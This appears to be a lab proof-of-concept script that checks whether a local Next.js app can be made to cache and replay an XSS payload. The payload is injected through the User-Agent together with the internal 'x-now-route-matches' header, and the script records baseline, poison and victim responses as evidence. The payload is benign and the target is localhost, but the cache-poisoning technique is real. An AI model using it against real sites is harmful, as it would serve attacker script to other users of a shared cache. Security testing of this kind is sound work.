import { createHash } from 'node:crypto';
import { mkdir, writeFile } from 'node:fs/promises';
import { join, resolve } from 'node:path';

const baseUrl = process.env.BASE_URL || 'http://127.0.0.1:3007';
const evidenceDirectory = resolve(process.cwd(), process.env.EVIDENCE_DIR || 'evidence/xss-latest');
const payload = '<img src=x onerror="document.documentElement.dataset.lab07Xss=\'executed\'">';

async function request(path, headers = {}) {
    const response = await fetch(`${baseUrl}${path}`, { headers });
    const body = await response.text();
    return {
        status: response.status,
        contentType: response.headers.get('content-type'),
        cacheControl: response.headers.get('cache-control'),
        body,
        digest: createHash('sha256').update(body).digest('hex')
    };
}

function extractAnnouncement(body) {
    try {
        return JSON.parse(body)?.pageProps?.announcementHtml ?? null;
    } catch {
        return body.includes(payload) ? payload : null;
    }
}

function extractRenderId(body) {
    const htmlMatch = body.match(/<dd id="render-id">([^<]+)<\/dd>/);
    if (htmlMatch) return htmlMatch[1];

    try {
        return JSON.parse(body)?.pageProps?.renderId ?? null;
    } catch {
        return null;
    }
}

const baseline = await request('/xss', { 'user-agent': 'LAB07-XSS-BASELINE' });
const poison = await request('/xss', {
    'x-now-route-matches': '1',
    'user-agent': payload
});
const victim = await request('/xss', { 'user-agent': 'CLEAN-VICTIM' });

const poisonAnnouncement = extractAnnouncement(poison.body);
const victimAnnouncement = extractAnnouncement(victim.body);
const poisonRenderId = extractRenderId(poison.body);
const victimRenderId = extractRenderId(victim.body);
const replayedPayload =
    poisonAnnouncement === payload &&
    victimAnnouncement === payload &&
    poisonRenderId &&
    poisonRenderId === victimRenderId &&
    poison.digest === victim.digest;
const result = {
    baseUrl,
    nextVersion: process.env.NEXT_VERSION || 'unknown',
    payload,
    baseline: { ...baseline, body: undefined, renderId: extractRenderId(baseline.body) },
    poison: { ...poison, body: undefined, renderId: poisonRenderId },
    victim: { ...victim, body: undefined, renderId: victimRenderId },
    nativeReplay: replayedPayload,
    replayServedAsHtml: replayedPayload && Boolean(victim.contentType?.includes('text/html'))
};

await mkdir(evidenceDirectory, { recursive: true });
await Promise.all([
    writeFile(join(evidenceDirectory, 'baseline-response.txt'), baseline.body),
    writeFile(join(evidenceDirectory, 'poison-response.txt'), poison.body),
    writeFile(join(evidenceDirectory, 'victim-response.txt'), victim.body),
    writeFile(join(evidenceDirectory, 'summary.json'), `${JSON.stringify(result, null, 2)}\n`)
]);

console.log(JSON.stringify(result, null, 2));

if (!result.replayServedAsHtml) {
    console.error('xss-replay FAIL: replay is absent or the normal response is not served as HTML.');
    process.exit(1);
}

console.log('xss-replay PASS: the replayed local-only payload is served as HTML; browser execution is verified separately.');
